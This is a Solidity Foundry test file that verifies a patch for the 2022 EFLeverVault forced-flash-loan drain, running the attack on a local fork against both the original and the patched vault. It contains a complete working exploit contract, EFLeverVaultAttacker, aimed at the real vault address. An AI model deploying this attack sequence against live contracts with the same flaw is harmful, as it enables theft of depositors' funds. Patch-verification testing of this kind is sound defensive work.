// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the EFLeverVault (Oct 2022) forced-flash-loan drain.
//
// The fix (patch/fix.diff): the vault sets a private `is_loan` flag only around its own
// Balancer flashLoan calls (new internal `_flashLoan` helper), and receiveFlashLoan
// requires it ("NOT_LOAN_REQUESTED"), the pattern Earning.Farm's rebuilt strategy uses in
// BalancerReceiver. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/EFLeverVault.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-EFLeverVault_exp --match-path test/EFLeverVault_patch.sol -vv

interface IWETH9 {
    function deposit() external payable;
    function balanceOf(address) external view returns (uint256);
}

interface IEFVault {
    function deposit(uint256) external payable;
    function withdraw(uint256) external;
    function getDebt() external view returns (uint256);
    function getCollecteral() external view returns (uint256);
    function getVirtualPrice() external view returns (uint256);
    function owner() external view returns (address);
    function pause() external;
    function is_paused() external view returns (bool);
}

interface IBalancerFlashLoan {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface IERC20Balance {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

IWETH9 constant WETH = IWETH9(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IEFVault constant VAULT = IEFVault(0xe39fd820B58f83205Db1D9225f28105971c3D309);
IBalancerFlashLoan constant BALANCER = IBalancerFlashLoan(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IERC20Balance constant EF_TOKEN = IERC20Balance(0xBAe7EC1BAaAe7d5801ad41691A2175Aa11bcba19);

/// The DeFiHackLabs attack from test/EFLeverVault_exp.sol (inline in its ContractTest),
/// moved into its own contract so it can run against both versions. Same calls, same numbers.
contract EFLeverVaultAttacker {
    function run() external payable {
        uint256 ethBalanceBefore = address(this).balance - msg.value;

        // 1. Deposit 0.1 ETH for a dust ef_token position.
        VAULT.deposit{value: 1e17}(1e17);

        // 2. Open a Balancer flash loan for the vault with userData "0x2" (the withdraw path).
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 1000 * 1e18;
        bytes memory userData = "0x2";
        BALANCER.flashLoan(address(VAULT), tokens, amounts, userData);

        // 3. Withdraw 0.09 ef: the vault pays out its whole ETH balance.
        VAULT.withdraw(9e16);

        // 4. Wrap the ETH received to WETH.
        uint256 ethProfit = address(this).balance - ethBalanceBefore;
        WETH.deposit{value: ethProfit}();
    }

    receive() external payable {}
}

contract EFLeverVaultPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe39fd820b58f83205db1d9225f28105971c3d309.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_746_199);
        vm.label(address(VAULT), "EFLeverVault");
        vm.label(address(BALANCER), "BalancerVault");
        vm.label(address(WETH), "WETH");
        vm.label(address(EF_TOKEN), "ef_token");
    }

    function _applyPatch() internal {
        vm.etch(address(VAULT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (EFLeverVaultAttacker) {
        return new EFLeverVaultAttacker{salt: bytes32(uint256(0xef))}();
    }

    /// Control: the unpatched vault is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsVault() public {
        uint256 collateralBefore = VAULT.getCollecteral();
        uint256 debtBefore = VAULT.getDebt();
        EFLeverVaultAttacker attacker = _newAttacker();
        vm.deal(address(this), 0.1 ether);
        attacker.run{value: 0.1 ether}();

        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH (0.1 ETH in)", profit, 18);
        emit log_named_decimal_uint("vulnerable: vault equity before", collateralBefore - debtBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault equity after", VAULT.getCollecteral() - VAULT.getDebt(), 18);
        assertGt(profit, 400 ether, "vulnerable vault should be drained");
    }

    /// The patched vault: the same attack reverts, and the vault keeps its Aave position.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 collateralBefore = VAULT.getCollecteral();
        uint256 debtBefore = VAULT.getDebt();
        uint256 supplyBefore = EF_TOKEN.totalSupply();

        EFLeverVaultAttacker attacker = _newAttacker();
        vm.deal(address(this), 0.1 ether);
        vm.expectRevert(bytes("NOT_LOAN_REQUESTED"));
        attacker.run{value: 0.1 ether}();

        emit log_named_decimal_uint("patched: vault collateral (ETH value)", VAULT.getCollecteral(), 18);
        emit log_named_decimal_uint("patched: vault debt (ETH value)", VAULT.getDebt(), 18);
        assertEq(VAULT.getCollecteral(), collateralBefore, "collateral untouched");
        assertEq(VAULT.getDebt(), debtBefore, "debt untouched");
        assertEq(EF_TOKEN.totalSupply(), supplyBefore, "no ef minted or burned");
        assertEq(address(VAULT).balance, 0, "no ETH left in the vault to sweep");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(address(this).balance, 0.1 ether, "the 0.1 ETH deposit is rolled back too");
    }

    /// The direct forced loan alone is refused, with no other step around it.
    function test_patched_directFlashLoanRefused() public {
        _applyPatch();
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 1000 * 1e18;
        vm.expectRevert(bytes("NOT_LOAN_REQUESTED"));
        BALANCER.flashLoan(address(VAULT), tokens, amounts, "0x2");
    }

    /// The vault still works: an honest deposit and full withdrawal go through its own
    /// flash loans and return about the deposit (minus the Curve stETH/ETH spread).
    function test_patched_depositAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 10 ether);

        uint256 supplyBefore = EF_TOKEN.totalSupply();
        vm.prank(alice);
        VAULT.deposit{value: 10 ether}(10 ether);
        uint256 shares = EF_TOKEN.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice ef minted for 10 ETH", shares, 18);
        assertGt(shares, 0, "shares minted");
        // _earnReward() may also mint the fee pool its accrued fee, so supply grows by at least `shares`.
        assertGe(EF_TOKEN.totalSupply(), supplyBefore + shares, "supply includes alice's shares");

        vm.prank(alice);
        VAULT.withdraw(shares);
        emit log_named_decimal_uint("patched: alice ETH back after full withdraw", alice.balance, 18);
        assertEq(EF_TOKEN.balanceOf(alice), 0, "shares burned");
        assertGt(alice.balance, 9.5 ether, "honest withdrawal returns ~the deposit");
        assertLt(alice.balance, 10.5 ether, "and not more");
        assertEq(address(VAULT).balance, 0, "nothing left over in the vault");
    }

    /// The owner's emergency pause (a full-debt "0x2" flash loan) still works.
    function test_patched_ownerPauseStillWorks() public {
        _applyPatch();
        vm.prank(VAULT.owner());
        VAULT.pause();
        emit log_named_decimal_uint("patched: ETH held after pause", address(VAULT).balance, 18);
        assertTrue(VAULT.is_paused(), "paused");
        assertEq(VAULT.getDebt(), 0, "Aave debt fully repaid");
        assertGt(address(VAULT).balance, 100 ether, "equity unwound to ETH");
    }

    receive() external payable {}
}
